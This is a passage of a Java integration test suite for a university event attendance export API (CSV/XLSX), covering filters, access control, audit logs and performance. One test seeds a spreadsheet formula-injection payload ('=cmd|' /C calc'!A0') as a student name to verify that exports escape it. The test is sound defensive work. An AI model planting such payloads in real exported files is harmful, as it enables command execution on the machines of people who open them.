            assertDoesNotContainAny(xlsxCellsText.toString(), forbiddenCanaries, "XLSX cell text");

            Map<String, String> xmlEntries = readAllXlsxXmlEntries(xlsxBytes);
            assertThat(xmlEntries).containsKey("xl/worksheets/sheet1.xml");
            for (Map.Entry<String, String> entry : xmlEntries.entrySet()) {
                assertThat(XML_FORMULA_TAG_PATTERN.matcher(entry.getValue()).find()).isFalse();
                assertDoesNotContainAny(entry.getValue(), forbiddenCanaries, "XLSX XML entry " + entry.getKey());
            }
        }
    }

    @Test
    @DisplayName("QE-63 QA IT 4: Đủ 6 phương thức, đối chiếu 1-1 /participants, tập rỗng lọc, RBAC đa vai trò/thu hồi & truy vấn ngược QE-23 audit")
    void verifiesFullFilterMatrixParticipantsReconciliationEmptySetsRbacAndQe23AuditLogs() throws Exception {
        String tag = shortTag();
        UUID deptA = support.createDepartment("DA_" + tag, "Khoa Công nghệ " + tag);
        UUID classA = support.createClass("CA_" + tag, "CNTT 49A", "Khoa Công nghệ", deptA);
        UUID classV1 = support.createClass("CV1_" + tag, "Lớp V1 Không Khoa", "Khoa V1 Fallback " + tag, null);

        Event event = support.createEvent(
                owner01Id,
                "Sự kiện Ma Trận Lọc & Đối Soát " + tag,
                "Hội thảo khoa học",
                EventStatus.PUBLISHED,
                AttendanceMethod.DYNAMIC_QR,
                FUTURE_START,
                FUTURE_START.minus(15, ChronoUnit.MINUTES),
                FUTURE_START,
                null,
                100,
                5,
                Set.of(classA, classV1),
                null,
                null,
                null
        );
        Event owner02Event = support.createEvent(
                owner02Id,
                "Sự kiện Owner02 Tách Phạm Vi " + tag,
                "Workshop",
                EventStatus.PUBLISHED,
                AttendanceMethod.DYNAMIC_QR,
                FUTURE_START,
                FUTURE_START.minus(15, ChronoUnit.MINUTES),
                FUTURE_START,
                null,
                50,
                3,
                Set.of(classA),
                null,
                null,
                null
        );

        String qrCode = "004652" + tag + "1";
        String gpsCode = "004652" + tag + "2";
        String evCode = "004652" + tag + "3";
        String proxyCode = "004652" + tag + "4";
        String offQrCode = "004652" + tag + "5";
        String offGpsCode = "004652" + tag + "6";
        String waitingCode = "004652" + tag + "7";
        String cancelledCode = "004652" + tag + "8";
        String noShowCode = "004652" + tag + "9";

        UUID svQr = support.createStudent("qa_m1_" + tag, qrCode, "Nguyễn Phương Phương 1", classA);
        UUID svGps = support.createStudent("qa_m2_" + tag, gpsCode, "Trần Văn Back\\slash 100% _test", classA);
        UUID svEv = support.createStudent("qa_m3_" + tag, evCode, "Lê Thị Phương Mai", classA);
        UUID svProxy = support.createStudent("qa_m4_" + tag, proxyCode, "Phạm Minh Tuấn", classV1);
        UUID svOffQr = support.createStudent("qa_m5_" + tag, offQrCode, "Hoàng Anh Khoa", classA);
        UUID svOffGps = support.createStudent("qa_m6_" + tag, offGpsCode, "Đỗ Phương Nam", classA);
        UUID svWait = support.createStudent("qa_w_" + tag, waitingCode, "Võ Danh Sách Chờ", classA);
        UUID svCancel = support.createStudent("qa_c_" + tag, cancelledCode, "Nguyễn Hủy Đăng Ký", classA);
        UUID svNoShow = support.createStudent("qa_n_" + tag, noShowCode, "Đặng Vắng Mặt", classA);
        UUID svNullClass = support.createStudent("qa_null_" + tag, null, "Zzz Khách Ngoài Lớp", null);

        Instant base = FUTURE_START.minus(3, ChronoUnit.HOURS);
        support.insertRegistration(event.getId(), svQr, RegistrationStatus.REGISTERED, base.plusSeconds(1), null);
        support.insertRegistration(event.getId(), svGps, RegistrationStatus.REGISTERED, base.plusSeconds(2), null);
        support.insertRegistration(event.getId(), svEv, RegistrationStatus.REGISTERED, base.plusSeconds(3), null);
        support.insertRegistration(event.getId(), svProxy, RegistrationStatus.REGISTERED, base.plusSeconds(4), null);
        support.insertRegistration(event.getId(), svOffQr, RegistrationStatus.REGISTERED, base.plusSeconds(5), null);
        support.insertRegistration(event.getId(), svOffGps, RegistrationStatus.REGISTERED, base.plusSeconds(6), null);
        support.insertRegistration(event.getId(), svWait, RegistrationStatus.WAITING_LIST, base.plusSeconds(7), 1L);
        support.insertRegistration(event.getId(), svCancel, RegistrationStatus.CANCELLED, base.plusSeconds(8), null);
        support.insertRegistration(event.getId(), svNoShow, RegistrationStatus.NO_SHOW, base.plusSeconds(9), null);
        support.insertRegistration(event.getId(), svNullClass, RegistrationStatus.REGISTERED, base.plusSeconds(10), null);

        support.insertAttendance(event.getId(), svQr, "DYNAMIC_QR", "ACCEPTED", base.plusSeconds(20), null, null, null, null, null);
        support.insertAttendance(event.getId(), svGps, "GPS", "ACCEPTED", base.plusSeconds(21), 13.75, 109.21, 5.0, 10.0, null);
        support.insertAttendance(event.getId(), svEv, "EVIDENCE", "PENDING", base.plusSeconds(22), null, null, null, null, null);
        support.insertAttendance(event.getId(), svProxy, "PROXY_EVIDENCE", "REJECTED", base.plusSeconds(23), null, null, null, null, null);
        support.insertAttendance(event.getId(), svOffQr, "OFFLINE_QR", "ACCEPTED", base.plusSeconds(24), null, null, null, null, null);
        support.insertAttendance(event.getId(), svOffGps, "OFFLINE_GPS", "ACCEPTED", base.plusSeconds(25), 13.75, 109.21, 6.0, 12.0, null);

        // 1. Đủ 6 phương thức điểm danh
        Map<String, String> methodToCode = Map.of(
                "DYNAMIC_QR", qrCode,
                "GPS", gpsCode,
                "EVIDENCE", evCode,
                "PROXY_EVIDENCE", proxyCode,
                "OFFLINE_QR", offQrCode,
                "OFFLINE_GPS", offGpsCode
        );
        for (Map.Entry<String, String> entry : methodToCode.entrySet()) {
            List<CSVRecord> rows = parseCsvRecords(
                    performExport(event.getId(), owner01Token, Map.of("method", entry.getKey())).getContentAsByteArray());
            assertThat(rows).hasSize(2);
            assertThat(rows.get(1).get(4)).isEqualTo(entry.getValue());
            assertThat(rows.get(1).get(12)).isEqualTo(entry.getKey());
        }

        // 2. Đủ 4 trạng thái đăng ký + lớp V1 COALESCE(d.name, c.faculty_name) + NULLS LAST cho sv không lớp
        for (Map.Entry<String, String> regCheck : Map.of(
                "WAITING_LIST", waitingCode,
                "CANCELLED", cancelledCode,
                "NO_SHOW", noShowCode
        ).entrySet()) {
            List<CSVRecord> rows = parseCsvRecords(
                    performExport(event.getId(), owner01Token, Map.of("status", regCheck.getKey())).getContentAsByteArray());
            assertThat(rows).hasSize(2);
            assertThat(rows.get(1).get(4)).isEqualTo(regCheck.getValue());
        }

        List<CSVRecord> v1ClassRows = parseCsvRecords(
                performExport(event.getId(), owner01Token, Map.of("classId", classV1.toString())).getContentAsByteArray());
        assertThat(v1ClassRows).hasSize(2);
        assertThat(v1ClassRows.get(1).get(4)).isEqualTo(proxyCode);
        assertThat(v1ClassRows.get(1).get(8)).isEqualTo("Khoa V1 Fallback " + tag);

        List<CSVRecord> allRows = parseCsvRecords(performExport(event.getId(), owner01Token, Map.of()).getContentAsByteArray());
        assertThat(allRows).hasSize(11);
        CSVRecord lastRow = allRows.get(allRows.size() - 1);
        assertThat(lastRow.get(4)).isEmpty(); // student_code ASC NULLS LAST
        assertThat(lastRow.get(5)).isEqualTo("Zzz Khách Ngoài Lớp");
        assertThat(lastRow.get(6)).isEmpty();
        assertThat(lastRow.get(7)).isEmpty();
        assertThat(lastRow.get(8)).isEmpty();

        // 3. Thoát ký tự \, %, _, format hoa/bỏ qua và validation 400
        assertThat(parseCsvRecords(performExport(event.getId(), owner01Token, Map.of("q", "Back\\slash"))
                .getContentAsByteArray())).hasSize(2);
        assertThat(parseCsvRecords(performExport(event.getId(), owner01Token, Map.of("q", "100%"))
                .getContentAsByteArray())).hasSize(2);
        assertThat(parseCsvRecords(performExport(event.getId(), owner01Token, Map.of("q", "_test"))
                .getContentAsByteArray())).hasSize(2);
        assertThat(parseCsvRecords(performExport(event.getId(), owner01Token, Map.of("q", "100_"))
                .getContentAsByteArray())).hasSize(1);

        MockHttpServletResponse upperXlsx = performExport(event.getId(), owner01Token, Map.of("format", "XLSX"));
        try (XSSFWorkbook wb = parseXlsx(upperXlsx.getContentAsByteArray())) {
            assertThat(wb.getSheet("Attendance").getLastRowNum()).isEqualTo(10);
        }

        mockMvc.perform(get(EXPORT_PATH, event.getId())
                        .param("format", "")
                        .param("q", "a".repeat(201))
                        .header(AUTHORIZATION, "Bearer " + owner01Token))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.code").value("VALIDATION_FAILED"))
                .andExpect(jsonPath("$.details.fields.format").exists())
                .andExpect(jsonPath("$.details.fields.q").exists());

        // 4. Đối chiếu 1-1 với GET /api/v1/events/{id}/participants qua 4 tổ hợp lọc
        List<Map<String, String>> reconciliations = List.of(
                Map.of("status", "REGISTERED", "attendance", "ACCEPTED"),
                Map.of("status", "REGISTERED", "attendance", "NOT_CHECKED_IN"),
                Map.of("status", "WAITING_LIST"),
                Map.of("status", "REGISTERED", "q", "Phương")
        );
        for (Map<String, String> filterParams : reconciliations) {
            var partReq = get(PARTICIPANTS_PATH, event.getId())
                    .param("size", "100")
                    .header(AUTHORIZATION, "Bearer " + owner01Token);
            filterParams.forEach(partReq::param);
            String partJson = mockMvc.perform(partReq)
                    .andExpect(status().isOk())
                    .andReturn().getResponse().getContentAsString(StandardCharsets.UTF_8);

            int totalElements = JsonPath.read(partJson, "$.totalElements");
            List<String> participantCodes = JsonPath.read(partJson, "$.content[*].studentCode");
            List<String> expectedNormalizedCodes = participantCodes.stream()
                    .map(code -> code == null ? "" : code)
                    .toList();

            MockHttpServletResponse csvMatch = performExport(event.getId(), owner01Token, filterParams);
            assertThat(csvMatch.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT))
                    .isEqualTo(String.valueOf(totalElements));
            List<CSVRecord> csvMatchRows = parseCsvRecords(csvMatch.getContentAsByteArray());
            assertThat(csvMatchRows).hasSize(totalElements + 1);
            assertThat(csvMatchRows.subList(1, csvMatchRows.size()).stream().map(r -> r.get(4)).toList())
                    .containsExactlyInAnyOrderElementsOf(expectedNormalizedCodes);

            Map<String, String> xlsxParams = new LinkedHashMap<>(filterParams);
            xlsxParams.put("format", "xlsx");
            MockHttpServletResponse xlsxMatch = performExport(event.getId(), owner01Token, xlsxParams);
            assertThat(xlsxMatch.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT))
                    .isEqualTo(String.valueOf(totalElements));
            try (XSSFWorkbook wb = parseXlsx(xlsxMatch.getContentAsByteArray())) {
                Sheet sheet = wb.getSheet("Attendance");
                assertThat(sheet.getLastRowNum()).isEqualTo(totalElements);
                List<String> xlsxCodes = new ArrayList<>();
                for (int r = 1; r <= sheet.getLastRowNum(); r++) {
                    xlsxCodes.add(sheet.getRow(r).getCell(4).getStringCellValue());
                }
                assertThat(xlsxCodes).containsExactlyInAnyOrderElementsOf(expectedNormalizedCodes);
            }
        }

        // 5. Tập rỗng khi bộ lọc không khớp trên sự kiện có dữ liệu (cả CSV & XLSX)
        for (Map<String, String> emptyFilter : List.of(
                Map.of("q", "khong_ton_tai_xyz_" + tag),
                Map.of("departmentId", UUID.randomUUID().toString())
        )) {
            MockHttpServletResponse emptyCsv = performExport(event.getId(), owner01Token, emptyFilter);
            assertThat(emptyCsv.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("0");
            List<CSVRecord> emptyCsvRows = parseCsvRecords(emptyCsv.getContentAsByteArray());
            assertThat(emptyCsvRows).hasSize(1);
            assertThat(emptyCsvRows.get(0).toList()).containsExactlyElementsOf(EventAttendanceExportWriter.HEADERS);

            Map<String, String> emptyXlsxFilter = new LinkedHashMap<>(emptyFilter);
            emptyXlsxFilter.put("format", "xlsx");
            MockHttpServletResponse emptyXlsx = performExport(event.getId(), owner01Token, emptyXlsxFilter);
            assertThat(emptyXlsx.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("0");
            try (XSSFWorkbook wb = parseXlsx(emptyXlsx.getContentAsByteArray())) {
                Sheet sheet = wb.getSheet("Attendance");
                assertThat(sheet.getLastRowNum()).isZero();
                assertThat(sheet.getPhysicalNumberOfRows()).isEqualTo(1);
            }
        }

        // 6. RBAC đa vai trò, phiên bị thu hồi & sai HTTP method
        UUID dualBcsId = support.createUser("qa_dual_bcs_" + tag, List.of("STUDENT", "CLASS_REPRESENTATIVE"),
                "Dual BCS", "004653" + tag + "1", classA, null, null);
        UUID dualCvhtId = support.createUser("qa_dual_cvht_" + tag, List.of("CVHT", "STUDENT"),
                "Dual CVHT", "004653" + tag + "2", classA, null, null);
        UUID dualOwnerStudentId = support.createUser("qa_dual_own_" + tag, List.of("EVENT_OWNER", "STUDENT"),
                "Dual Owner", null, null, null, null);
        UUID dualAdminOwnerId = support.createUser("qa_dual_adm_" + tag, List.of("SYSTEM_ADMIN", "EVENT_OWNER"),
                "Dual Admin", null, null, null, null);

        String dualBcsToken = support.mintToken(dualBcsId, List.of("STUDENT", "CLASS_REPRESENTATIVE"), classA).token();
        String dualCvhtToken = support.mintToken(dualCvhtId, List.of("CVHT", "STUDENT"), classA).token();
        String dualOwnerToken = support.mintToken(dualOwnerStudentId, List.of("EVENT_OWNER", "STUDENT"), null).token();
        String dualAdminToken = support.mintToken(dualAdminOwnerId, List.of("SYSTEM_ADMIN", "EVENT_OWNER"), null).token();

        Event dualOwnEvent = support.createEvent(dualOwnerStudentId, "Sự kiện Dual Owner " + tag, "Workshop",
                EventStatus.DRAFT, AttendanceMethod.DYNAMIC_QR, FUTURE_START,
                FUTURE_START.minus(15, ChronoUnit.MINUTES), FUTURE_START, null, 20, 2, Set.of(classA),
                null, null, null);

        for (String deniedDual : List.of(dualBcsToken, dualCvhtToken)) {
            mockMvc.perform(get(EXPORT_PATH, event.getId()).header(AUTHORIZATION, "Bearer " + deniedDual))
                    .andExpect(status().isForbidden());
            mockMvc.perform(get(ADMIN_EXPORT_EVENTS_PATH).header(AUTHORIZATION, "Bearer " + deniedDual))
                    .andExpect(status().isForbidden());
            mockMvc.perform(get(EXPORT_DEPARTMENTS_PATH).header(AUTHORIZATION, "Bearer " + deniedDual))
                    .andExpect(status().isForbidden());
        }

        performExport(dualOwnEvent.getId(), dualOwnerToken, Map.of("format", "csv"));
        mockMvc.perform(get(EXPORT_DEPARTMENTS_PATH).header(AUTHORIZATION, "Bearer " + dualOwnerToken))
                .andExpect(status().isOk());
        mockMvc.perform(get(ADMIN_EXPORT_EVENTS_PATH).header(AUTHORIZATION, "Bearer " + dualOwnerToken))
                .andExpect(status().isForbidden());

        String deniedAuditReqId = "qa-dual-denied-" + UUID.randomUUID();
        mockMvc.perform(get(EXPORT_PATH, owner02Event.getId())
                        .header("X-Request-Id", deniedAuditReqId)
                        .header(AUTHORIZATION, "Bearer " + dualOwnerToken))
                .andExpect(status().isNotFound())
                .andExpect(jsonPath("$.code").value("NOT_FOUND"));

        performExport(owner02Event.getId(), dualAdminToken, Map.of("format", "csv"));
        mockMvc.perform(get(ADMIN_EXPORT_EVENTS_PATH)
                        .param("q", tag)
                        .header(AUTHORIZATION, "Bearer " + dualAdminToken))
                .andExpect(status().isOk());

        MintedSession revokableSession = support.mintToken(admin01Id, List.of("SYSTEM_ADMIN"), null);
        support.revokeSession(revokableSession.sessionId());
        mockMvc.perform(get(EXPORT_PATH, event.getId())
                        .header(AUTHORIZATION, "Bearer " + revokableSession.token()))
                .andExpect(status().isUnauthorized())
                .andExpect(jsonPath("$.code").value("SESSION_REVOKED"));

        for (String targetPath : List.of(
                "/api/v1/events/" + event.getId() + "/export",
                ADMIN_EXPORT_EVENTS_PATH,
                EXPORT_DEPARTMENTS_PATH
        )) {
            mockMvc.perform(post(targetPath).header(AUTHORIZATION, "Bearer " + admin01Token))
                    .andExpect(status().isForbidden());
            mockMvc.perform(put(targetPath).header(AUTHORIZATION, "Bearer " + admin01Token))
                    .andExpect(status().isForbidden());
            mockMvc.perform(delete(targetPath).header(AUTHORIZATION, "Bearer " + admin01Token))
                    .andExpect(status().isForbidden());
        }

        // 7. Truy vấn ngược qua API thật QE-23 GET /api/v1/admin/audit-logs (không lộ từ khóa q thô)
        String successAuditReqId = "qa-audit-ok-" + UUID.randomUUID();
        mockMvc.perform(get(EXPORT_PATH, event.getId())
                        .param("format", "csv")
                        .param("q", "Phương")
                        .header("X-Request-Id", successAuditReqId)
                        .header(AUTHORIZATION, "Bearer " + owner01Token))
                .andExpect(status().isOk());

        String successAuditJson = mockMvc.perform(get(AUDIT_LOGS_PATH)
                        .param("action", "EVENT_EXPORT")
                        .param("targetId", event.getId().toString())
                        .param("requestId", successAuditReqId)
                        .header(AUTHORIZATION, "Bearer " + admin01Token))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.content.length()").value(1))
                .andExpect(jsonPath("$.content[0].outcome").value("SUCCESS"))
                .andExpect(jsonPath("$.content[0].targetType").value("EVENT"))
                .andExpect(jsonPath("$.content[0].targetId").value(event.getId().toString()))
                .andExpect(jsonPath("$.content[0].details.format").value("CSV"))
                .andExpect(jsonPath("$.content[0].details.filters.hasKeyword").value(true))
                .andReturn().getResponse().getContentAsString(StandardCharsets.UTF_8);
        assertThat(successAuditJson).doesNotContain("Phương");

        mockMvc.perform(get(AUDIT_LOGS_PATH)
                        .param("action", "EVENT_EXPORT_DENIED")
                        .param("targetId", owner02Event.getId().toString())
                        .param("requestId", deniedAuditReqId)
                        .header(AUTHORIZATION, "Bearer " + admin01Token))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.content.length()").value(1))
                .andExpect(jsonPath("$.content[0].outcome").value("DENIED"))
                .andExpect(jsonPath("$.content[0].reasonCode").value("OUT_OF_SCOPE"));
    }

    @Test
    @DisplayName("QE-63 QA IT 5: Tập dữ liệu lớn 3.000 dòng hỗn hợp (=cmd|, zero-width, tiếng Việt, số 0 đầu, canary Evidence URL) < 30s")
    void exportsThreeThousandMixedSecurityRowsWithinPerformanceSla() throws Exception {
        String tag = shortTag();
        String numTag = String.valueOf(ThreadLocalRandom.current().nextInt(1000, 9999));
        UUID deptId = support.createDepartment("BM_" + tag, "Khoa Quy Mô Lớn");
        UUID classId = support.createClass("CM_" + tag, "K49 CNTT Hỗn Hợp", "Khoa CNTT", deptId);
        Event event = support.createEvent(
                owner01Id,
                "Sự kiện Hỗn Hợp 3.000 SV " + tag,
                "Hội thảo khoa học",
                EventStatus.PUBLISHED,
                AttendanceMethod.EVIDENCE,
                FUTURE_START,
                FUTURE_START.minus(15, ChronoUnit.MINUTES),
                FUTURE_START,
                FUTURE_START.plus(2, ChronoUnit.HOURS),
                3500,
                5,
                Set.of(classId),
                null,
                null,
                null
        );

        String bulkPrefix = "qa63_mix_" + tag + "_";
        support.trackBulkLoginPrefix(bulkPrefix);
        String cmdPayload = "=cmd|' /C calc'!A0";
        String zwPayload = "\u200B+1+1";

        jdbcClient.sql("""
                INSERT INTO app_user (id, login_id, password_hash, full_name, student_code, class_id, status)
                SELECT gen_random_uuid(),
                       :bulkPrefix || LPAD(gs::text, 4, '0'),
                       :pwHash,
                       CASE
                           WHEN gs = 10 THEN :cmdPayload
                           WHEN gs = 20 THEN :zwPayload
                           ELSE 'Nguyễn Thị Phương Thảo ' || LPAD(gs::text, 4, '0')
                       END,
                       '00' || :numTag || LPAD(gs::text, 4, '0'),
                       :classId,
                       'ACTIVE'
                FROM generate_series(1, 3000) AS gs
                """)
                .param("bulkPrefix", bulkPrefix)
                .param("pwHash", DUMMY_BCRYPT)
                .param("cmdPayload", cmdPayload)
                .param("zwPayload", zwPayload)
                .param("numTag", numTag)
                .param("classId", classId)
                .update();

        jdbcClient.sql("""
                INSERT INTO registrations (id, event_id, student_id, status, created_at, updated_at)
                SELECT gen_random_uuid(), :eventId, u.id, 'REGISTERED', :ts, :ts
                FROM app_user u
                WHERE u.login_id LIKE :prefixPattern
                """)
                .param("eventId", event.getId())
                .param("ts", Timestamp.from(FUTURE_START.minus(2, ChronoUnit.HOURS)))
                .param("prefixPattern", bulkPrefix + "%")
                .update();

        jdbcClient.sql("""
                INSERT INTO attendances (id, event_id, student_id, method, status, recorded_at, created_at)
                SELECT gen_random_uuid(),
                       :eventId,
                       u.id,
                       CASE WHEN RIGHT(u.login_id, 4)::int <= 1500 THEN 'DYNAMIC_QR' ELSE 'EVIDENCE' END,
                       CASE WHEN RIGHT(u.login_id, 4)::int <= 1500 THEN 'ACCEPTED' ELSE 'PENDING' END,
                       :ts,
                       :ts
                FROM app_user u
                WHERE u.login_id LIKE :prefixPattern
                  AND RIGHT(u.login_id, 4)::int <= 2000
                """)
                .param("eventId", event.getId())
                .param("ts", Timestamp.from(FUTURE_START.plus(5, ChronoUnit.MINUTES)))
                .param("prefixPattern", bulkPrefix + "%")
                .update();

        String bulkStoragePrefix = "https://private.qnu.edu.vn/bulk/ev-" + bulkPrefix;
        jdbcClient.sql("""
                INSERT INTO attendance_evidences (
                    id, attendance_id, event_id, student_id, submitted_by, is_proxy, storage_key, mime_type, file_size_bytes
                )
                SELECT gen_random_uuid(),
                       a.id,
                       a.event_id,
                       a.student_id,
                       a.student_id,
                       false,
                       :storagePrefix || RIGHT(u.login_id, 4),
                       'image/png',
                       1024
                FROM attendances a
                JOIN app_user u ON u.id = a.student_id
                WHERE a.event_id = :eventId
                  AND a.status = 'PENDING'
                """)
                .param("storagePrefix", bulkStoragePrefix)
                .param("eventId", event.getId())
                .update();

        long csvStart = System.nanoTime();
        MockHttpServletResponse csvResp = performExport(event.getId(), owner01Token, Map.of("format", "csv"));
        long csvElapsedMs = (System.nanoTime() - csvStart) / 1_000_000L;
        assertThat(csvElapsedMs).isLessThan(30_000L);
        assertThat(csvResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("3000");

        String csvRaw = decodeUtf8CsvStrippingBom(csvResp.getContentAsByteArray());
        assertThat(csvRaw).doesNotContain(bulkStoragePrefix);
        List<CSVRecord> csvRows = parseCsvRecords(csvResp.getContentAsByteArray());
        assertThat(csvRows).hasSize(3001);
        assertThat(csvRows.get(1).get(4)).isEqualTo("00" + numTag + "0001");
        assertThat(csvRows.get(10).get(5)).isEqualTo("'" + cmdPayload);
        assertThat(csvRows.get(20).get(5)).isEqualTo("'" + zwPayload);
        assertThat(csvRows.get(3000).get(4)).isEqualTo("00" + numTag + "3000");

        long xlsxStart = System.nanoTime();
        MockHttpServletResponse xlsxResp = performExport(event.getId(), owner01Token, Map.of("format", "xlsx"));
        long xlsxElapsedMs = (System.nanoTime() - xlsxStart) / 1_000_000L;
        assertThat(xlsxElapsedMs).isLessThan(30_000L);
        assertThat(xlsxResp.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("3000");
        byte[] xlsxBytes = xlsxResp.getContentAsByteArray();

        try (XSSFWorkbook wb = parseXlsx(xlsxBytes)) {
            Sheet sheet = wb.getSheet("Attendance");
            assertThat(sheet.getLastRowNum()).isEqualTo(3000);
            for (int r = 1; r <= sheet.getLastRowNum(); r++) {
                Row row = sheet.getRow(r);
                for (int col = 0; col < 15; col++) {
                    assertThat(row.getCell(col).getCellType()).isNotEqualTo(CellType.FORMULA);
                }
            }
            assertThat(sheet.getRow(1).getCell(4).getStringCellValue()).isEqualTo("00" + numTag + "0001");
            assertThat(sheet.getRow(10).getCell(5).getStringCellValue()).isEqualTo("'" + cmdPayload);
            assertThat(sheet.getRow(20).getCell(5).getStringCellValue()).isEqualTo("'" + zwPayload);
            assertThat(sheet.getRow(3000).getCell(4).getStringCellValue()).isEqualTo("00" + numTag + "3000");
        }
        Map<String, String> xmlEntries = readAllXlsxXmlEntries(xlsxBytes);
        for (Map.Entry<String, String> entry : xmlEntries.entrySet()) {
            assertThat(XML_FORMULA_TAG_PATTERN.matcher(entry.getValue()).find()).isFalse();
            assertThat(entry.getValue()).doesNotContain(bulkStoragePrefix);
        }

        MockHttpServletResponse acceptedCsv = performExport(event.getId(), owner01Token,
                Map.of("format", "csv", "attendance", "ACCEPTED"));
        assertThat(acceptedCsv.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("1500");
        assertThat(parseCsvRecords(acceptedCsv.getContentAsByteArray())).hasSize(1501);

        MockHttpServletResponse pendingCsv = performExport(event.getId(), owner01Token,
                Map.of("format", "csv", "attendance", "PENDING"));
        assertThat(pendingCsv.getHeader(EventAttendanceExportController.HEADER_EXPORT_ROW_COUNT)).isEqualTo("500");
        assertThat(parseCsvRecords(pendingCsv.getContentAsByteArray())).hasSize(501);
    }

    private MockHttpServletResponse performExport(UUID eventId, String token, Map<String, String> params) throws Exception {
        var req = get(EXPORT_PATH, eventId).header(AUTHORIZATION, "Bearer " + token);
        params.forEach(req::param);
        return mockMvc.perform(req)
                .andExpect(status().isOk())
                .andReturn()
                .getResponse();
    }

    private static void assertDoesNotContainAny(String content, List<String> forbiddenCanaries, String context) {
        for (String canary : forbiddenCanaries) {
            assertThat(content)
                    .as("%s must not contain sensitive canary %s", context, canary)
                    .doesNotContain(canary);
        }
    }
}
